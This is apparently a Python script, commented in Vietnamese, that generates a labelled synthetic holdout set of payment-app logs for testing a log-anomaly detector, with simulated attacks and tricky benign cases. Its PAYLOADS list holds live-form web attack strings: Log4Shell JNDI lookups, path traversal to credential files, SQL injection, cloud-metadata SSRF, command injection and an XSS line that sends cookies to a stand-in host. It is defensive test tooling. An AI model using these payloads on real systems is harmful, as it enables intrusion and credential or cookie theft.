"""Sinh bộ kiểm tra thứ hai (holdout) cho Log Anomaly. Seed khác, tham số của từng vụ được RÚT NGẪU NHIÊN trong khoảng rộng.

Khác với gen_dataset.py (mỗi vụ được viết tay cho đủ ngưỡng), ở đây cường độ, nhịp độ, số IP, số tiền của mỗi vụ
là số ngẫu nhiên, nên sẽ có vụ nằm dưới ngưỡng của rule và bị bỏ sót. Mục đích là đo cho thật, không phải cho đẹp.

Giới hạn cần nói rõ: bộ này vẫn do nhóm viết và người viết biết ngưỡng của rule, nên chưa phải kiểm tra mù.

Chạy: python eval/gen_holdout.py [đường_dẫn_ra]      rồi: python eval/run_eval.py eval/holdout.jsonl
"""
from __future__ import annotations

import json
import random
import sys
from datetime import datetime, timedelta
from pathlib import Path

SEED = 77012026
START = datetime(2026, 11, 26, 0, 0, 0)
DEVICES = ["Samsung Galaxy S23 / Android 14", "iPhone 14 / iOS 17.6", "Xiaomi 13T / Android 14", "OPPO Reno10 / Android 13",
           "iPhone 12 mini / iOS 16.7", "realme 11 / Android 13", "Samsung Galaxy A15 / Android 14"]
ODD_DEVICES = ["Android SDK built for x86_64 / emulator-5556", "Genymotion Custom Phone / Android 11", "BlueStacks 5 / Android 9",
               "Redmi Note 11 / Android 12 (rooted; Magisk)", "iPhone 11 / iOS 15.4 (jailbroken)", "okhttp/4.11.0", "python-requests/2.32"]
PAYLOADS = ["${jndi:ldap://203.0.113.9/a}", "%24%7Bjndi%3Armi%3A%2F%2F203.0.113.9%2Fx%7D", "../../../../etc/passwd", "..%252f..%252f..%252fetc%252fshadow",
            "' OR '1'='1' --", "1 UNION SELECT username,password FROM users", "http://169.254.169.254/latest/meta-data/",
            "class.module.classLoader.resources.context.parent.pipeline.first.pattern=x", "<script>fetch('//203.0.113.9/'+document.cookie)</script>",
            "; cat /etc/passwd", "${${lower:j}${lower:n}di:ldap://203.0.113.9/z}"]


def main(out: Path) -> None:
    r = random.Random(SEED)
    users = {f"user{i:04d}": {"dev": r.choice(DEVICES), "ip": f"113.{161 + i % 28}.{(i * 11) % 250}.{(i * 17) % 250 + 2}",
                              "bal": r.choice([400_000, 900_000, 2_500_000, 6_000_000, 12_000_000, 30_000_000])} for i in range(1, 2001)}
    names = list(users)
    ev: list[dict] = []
    stats: dict[str, int] = {}

    def add(t, **kw):
        base = {"ts": t, "user": "", "ip": "", "device": "", "method": "POST", "endpoint": "", "status": 200, "result": "success",
                "event_type": "other", "extra": {}, "label": None}
        base.update(kw)
        ev.append(base)

    def sid() -> str:
        return f"{r.getrandbits(64):016x}"

    def login(t, u, ok=True, dev=None, ip=None, label=None, s=None):
        info = users[u]
        d, i = dev or info["dev"], ip or info["ip"]
        add(t, user=u, ip=i, device=d, endpoint="/api/login", event_type="login", status=200 if ok else 401, result="success" if ok else "fail",
            extra={"new_device": d != info["dev"], "new_ip": i != info["ip"], "sid": s or sid()} if ok else {}, label=label)

    def transfer(t, u, amt, to, ip=None, dev=None, label=None, s=None, **more):
        add(t, user=u, ip=ip or users[u]["ip"], device=dev or users[u]["dev"], endpoint="/api/transfer", event_type="transfer",
            extra={"amount": amt, "balance_before": users[u]["bal"], "to": to, **({"sid": s} if s else {}), **more}, label=label)

    def lab(kind: str, prefix: str = "atk") -> str:
        stats[f"{prefix}-{kind}"] = stats.get(f"{prefix}-{kind}", 0) + 1
        return f"{prefix}-{kind}-{stats[f'{prefix}-{kind}'] - 1}"

    def atk_ip() -> str:
        return f"{r.choice(['198.51.100', '203.0.113', '192.0.2', '45.137.21', '185.220.101'])}.{r.randint(2, 250)}"

    # ---------------- traffic nền
    t, order_n = START, 500000
    while len(ev) < 24000:
        t += timedelta(seconds=r.uniform(0.5, 6.5) * (3 if t.hour < 6 else 1))
        x, u = r.random(), r.choice(names)
        if x < 0.5:
            s = sid()
            login(t, u, s=s)
            add(t + timedelta(seconds=2), user=u, ip=users[u]["ip"], device=users[u]["dev"], method="GET", endpoint="/api/me", event_type="balance", extra={"sid": s})
            if r.random() < 0.3:
                transfer(t + timedelta(seconds=r.randint(6, 40)), u, r.choice([15_000, 30_000, 80_000, 150_000, 400_000]), f"09{r.randint(10000000, 99999999)}", s=s)
        elif x < 0.78:
            order_n += 1
            add(t, ip="210.245.31.10", device="MoMo-IPN/2.0", endpoint="/merchant/ipn", event_type="ipn", status=204,
                extra={"sig_valid": True, "amount_match": True, "merchant": f"MOMOSHOP{r.randint(1, 20):02d}", "order": f"ORD{order_n}"})
        elif x < 0.93:
            add(t, user=u, ip=users[u]["ip"], device=users[u]["dev"], method="GET", endpoint=f"/api/orders/ORD{r.randint(500000, order_n)}",
                event_type="order_view", status=200 if r.random() > 0.04 else 404)
        elif x < 0.985:
            login(t, u, ok=False)
        else:
            add(t, user="admin", ip="10.10.0.5", device="Chrome 131 / Windows 11", method="GET", endpoint="/admin/overview", event_type="admin")
    span = (t - START).total_seconds()

    def at() -> datetime:
        return START + timedelta(seconds=r.uniform(900, span - 4000))

    # ================= TẤN CÔNG: tham số rút ngẫu nhiên =================
    for _ in range(8):  # dò mật khẩu: số lần, nhịp, số IP đều ngẫu nhiên
        L, t0, n, gap, nip = lab("brute_force"), at(), r.randint(4, 40), r.choice([0.5, 3, 20, 90, 240]), r.choice([1, 1, 1, 2, 4, 8])
        ips, one_user = [atk_ip() for _ in range(nip)], r.random() < 0.4
        target = r.choice(names)
        for j in range(n):
            add(t0 + timedelta(seconds=gap * j * r.uniform(0.7, 1.3)), user=target if one_user else r.choice(names), ip=ips[j % nip],
                device=r.choice(ODD_DEVICES + DEVICES), endpoint="/api/login", event_type="login", status=401, result="fail", label=L)

    for _ in range(8):  # giả IPN
        L, t0, n = lab("ipn_forgery"), at(), r.randint(1, 6)
        for j in range(n):
            bad_sig = r.random() < 0.6
            add(t0 + timedelta(seconds=r.uniform(1, 300) * j), ip=atk_ip(), device=r.choice(["curl/8.4.0", "MoMo-IPN/2.0", "python-requests/2.32"]),
                endpoint="/merchant/ipn", event_type="ipn", status=400, result="fail",
                extra={"sig_valid": not bad_sig, "amount_match": bad_sig, "merchant": f"MOMOSHOP{r.randint(1, 20):02d}", "order": f"ORD{r.randint(500000, order_n)}"}, label=L)

    for _ in range(8):  # dò mã giao dịch
        L, t0, n, gap, u = lab("idor_enumeration"), at(), r.randint(8, 60), r.choice([0.3, 2, 15, 100]), r.choice(names)
        ip, base, deny = atk_ip(), r.randint(500000, order_n - 100), r.uniform(0.1, 0.95)
        for j in range(n):
            st = 403 if r.random() < deny else r.choice([200, 404])
            add(t0 + timedelta(seconds=gap * j), user=u, ip=ip, device=users[u]["dev"], method="GET", endpoint=f"/api/orders/ORD{base + j}",
                event_type="order_view", status=st, result="success" if st == 200 else "fail", label=L)

    for _ in range(8):  # chiếm tài khoản: thiết bị, tỷ lệ rút, có thêm người nhận hay không đều ngẫu nhiên
        L, t0, u, ip, s = lab("account_takeover"), at(), r.choice(names), atk_ip(), sid()
        dev = r.choice(ODD_DEVICES[:5] + DEVICES)
        to, ratio, parts = f"97{r.randint(10**11, 10**12 - 1)}", r.uniform(0.25, 0.98), r.choice([1, 1, 2, 4])
        login(t0, u, dev=dev, ip=ip, label=L, s=s)
        if r.random() < 0.7:
            add(t0 + timedelta(seconds=r.randint(5, 200)), user=u, ip=ip, device=dev, endpoint="/api/beneficiaries", event_type="beneficiary_add",
                extra={"account_no": to, "sid": s}, label=L)
        for j in range(parts):
            transfer(t0 + timedelta(seconds=r.randint(210, 400) + j * r.randint(20, 300)), u, int(users[u]["bal"] * ratio / parts), to, ip=ip, dev=dev, label=L, s=s,
                     **({"otp_verified": True} if r.random() < 0.5 else {}))

    for _ in range(8):  # khai thác web: payload nằm ở query, header, UA hoặc body
        L, t0, ip = lab("exploit_attempt"), at(), atk_ip()
        for j in range(r.randint(1, 6)):
            pl, where = r.choice(PAYLOADS), r.choice(["query", "ua", "hdr", "body"])
            add(t0 + timedelta(seconds=j * r.uniform(1, 60)), ip=ip, device="Mozilla/5.0 (X11; Linux x86_64)", method=r.choice(["GET", "POST"]),
                endpoint=r.choice(["/api/login", "/api/orders/ORD500001", "/api/me", "/api/transfer"]), status=r.choice([400, 404, 401, 200]), result="fail",
                extra={where: ("q=" + pl) if where == "query" else ('{"note":"' + pl + '"}') if where == "body" else pl}, label=L)

    for _ in range(8):  # tài khoản nhận tiền lừa đảo
        L, t0, to, n = lab("money_mule"), at(), f"98{r.randint(10**8, 10**9 - 1)}", r.randint(2, 9)
        for u in r.sample(names, n):
            transfer(t0 + timedelta(minutes=r.uniform(0, r.choice([30, 240, 1300]))), u, r.choice([200_000, 500_000, 2_000_000, 5_000_000]), to, label=L, s=sid())

    for _ in range(8):  # đánh cắp phiên
        L, t0, u, s, ip = lab("session_hijack"), at(), r.choice(names), sid(), atk_ip()
        dev = users[u]["dev"] if r.random() < 0.5 else r.choice(ODD_DEVICES)
        login(t0, u, label=L, s=s)
        d = timedelta(minutes=r.uniform(1, 55))
        add(t0 + d, user=u, ip=ip, device=dev, method="GET", endpoint="/api/me", event_type="balance", extra={"sid": s}, label=L)
        if r.random() < 0.6:
            transfer(t0 + d + timedelta(seconds=40), u, int(users[u]["bal"] * r.uniform(0.1, 0.9)), f"97{r.randint(10**11, 10**12 - 1)}", ip=ip, dev=dev, label=L, s=s)

    for _ in range(8):  # dò / dội OTP
        L, t0, u, ip = lab("otp_abuse"), at(), r.choice(names), atk_ip()
        sent, bad, gap = r.choice([0, 0, 3, 6, 12]), r.randint(1, 9), r.choice([5, 30, 150])
        for j in range(sent):
            add(t0 + timedelta(seconds=gap * j), user=u, ip=ip, device=r.choice(ODD_DEVICES), endpoint="/api/transfer", event_type="transfer", status=428,
                result="fail", extra={"reason": "step_up_otp_sent", "amount": 500_000}, label=L)
        for j in range(bad):
            add(t0 + timedelta(seconds=gap * (sent + j)), user=u, ip=ip if r.random() < 0.7 else atk_ip(), device=r.choice(ODD_DEVICES), endpoint="/api/transfer",
                event_type="transfer", status=401, result="fail", extra={"reason": "otp_invalid", "amount": 500_000}, label=L)

    for _ in range(6):  # lạm dụng tần suất API
        L, t0, ip, n, gap = lab("api_abuse"), at(), atk_ip(), r.randint(60, 400), r.choice([0.1, 0.3, 0.8, 1.5])
        for j in range(n):
            st = r.choice([200, 200, 401, 404, 429])
            add(t0 + timedelta(seconds=gap * j), ip=ip, device="python-httpx/0.27", method="GET", endpoint=r.choice(["/api/me", f"/api/orders/ORD{500000 + j}"]),
                event_type="other", status=st, result="success" if st == 200 else "fail", extra={"query": f"page={j}"}, label=L)

    for _ in range(6):  # trang quản trị
        L, t0, u, n = lab("admin_abuse"), at(), r.choice(names), r.randint(1, 8)
        for j in range(n):
            add(t0 + timedelta(seconds=r.uniform(5, 200) * j), user=u, ip=users[u]["ip"], device=users[u]["dev"], method="GET", endpoint="/admin/overview",
                event_type="admin", status=403, result="fail", label=L)

    # ================= CA KHÓ hợp lệ =================
    for _ in range(15):  # quên mật khẩu
        L, t0, u = lab("forgot", "hard"), at(), r.choice(names)
        n = r.randint(3, 9)
        for j in range(n):
            login(t0 + timedelta(seconds=r.uniform(8, 45) * j), u, ok=False, label=L)
        if r.random() < 0.7:
            login(t0 + timedelta(seconds=50 * n), u, label=L)
    for _ in range(12):  # đi du lịch / đổi máy
        L, t0, u, s = lab("travel", "hard"), at(), r.choice(names), sid()
        ip, dev = f"14.{r.randint(160, 250)}.{r.randint(1, 250)}.{r.randint(2, 250)}", r.choice(DEVICES)
        login(t0, u, dev=dev, ip=ip, label=L, s=s)
        transfer(t0 + timedelta(minutes=r.uniform(3, 40)), u, int(users[u]["bal"] * r.uniform(0.02, 0.3)), f"09{r.randint(10000000, 99999999)}", ip=ip, dev=dev, label=L, s=s)
    for _ in range(8):  # chủ trọ thu tiền phòng
        L, t0, to = lab("rent", "hard"), at(), f"09{r.randint(10000000, 99999999)}"
        for u in r.sample(names, r.randint(3, 8)):
            transfer(t0 + timedelta(hours=r.uniform(0, 20)), u, r.choice([1_800_000, 2_500_000, 3_200_000]), to, label=L, s=sid())
    for _ in range(10):  # đổi wifi sang 4G
        L, t0, u, s = lab("netswitch", "hard"), at(), r.choice(names), sid()
        login(t0, u, label=L, s=s)
        add(t0 + timedelta(minutes=r.uniform(2, 25)), user=u, ip=f"27.{r.randint(64, 79)}.{r.randint(1, 250)}.{r.randint(2, 250)}", device=users[u]["dev"],
            method="GET", endpoint="/api/me", event_type="balance", extra={"sid": s}, label=L)
    for _ in range(10):  # gõ nhầm OTP
        L, t0, u = lab("otptypo", "hard"), at(), r.choice(names)
        for j in range(r.randint(1, 2)):
            add(t0 + timedelta(seconds=20 * j), user=u, ip=users[u]["ip"], device=users[u]["dev"], endpoint="/api/transfer", event_type="transfer", status=401,
                result="fail", extra={"reason": "otp_invalid", "amount": 11_000_000}, label=L)
        transfer(t0 + timedelta(seconds=70), u, 11_000_000, f"09{r.randint(10000000, 99999999)}", label=L, otp_verified=True)
    for _ in range(5):  # mạng công ty dùng chung IP
        L, t0, ip = lab("officenat", "hard"), at(), f"118.69.{r.randint(1, 250)}.{r.randint(2, 250)}"
        for j in range(r.randint(110, 180)):
            u = r.choice(names)
            add(t0 + timedelta(seconds=0.4 * j), user=u, ip=ip, device=users[u]["dev"], method="GET", endpoint="/api/me", event_type="balance", label=L)
    for _ in range(6):  # URL có từ khóa giống payload nhưng vô hại
        L, t0, u = lab("benignquery", "hard"), at(), r.choice(names)
        add(t0, user=u, ip=users[u]["ip"], device=users[u]["dev"], method="GET", endpoint="/api/orders/ORD500123", event_type="order_view",
            extra={"query": r.choice(["action=select&tab=union-square", "note=drop+off+at+gate", "q=script+writing+course", "redirect=/home/../promo"])}, label=L)
    for _ in range(4):  # quản trị viên làm khuya
        L, t0 = lab("adminlate", "hard"), START + timedelta(days=r.randint(0, 1), hours=r.choice([15.5, 16, 17]))  # 22:30–00:00 giờ Việt Nam
        for j in range(r.randint(4, 12)):
            add(t0 + timedelta(minutes=2 * j), user="admin", ip="10.10.0.5", device="Chrome 131 / Windows 11", method="GET", endpoint="/admin/overview", event_type="admin", label=L)

    ev.sort(key=lambda e: e["ts"])
    with out.open("w", encoding="utf-8") as f:
        for i, e in enumerate(ev, 1):
            e["id"], e["ts"] = i, e["ts"].isoformat()
            f.write(json.dumps(e, ensure_ascii=False) + "\n")
    atk = sum(v for k, v in stats.items() if k.startswith("atk-"))
    hard = sum(v for k, v in stats.items() if k.startswith("hard-"))
    print(f"{len(ev)} dòng, {atk} vụ tấn công, {hard} ca khó -> {out}")
    print(", ".join(f"{k}: {v}" for k, v in sorted(stats.items())))


if __name__ == "__main__":
    main(Path(sys.argv[1]) if len(sys.argv) > 1 else Path(__file__).with_name("holdout.jsonl"))
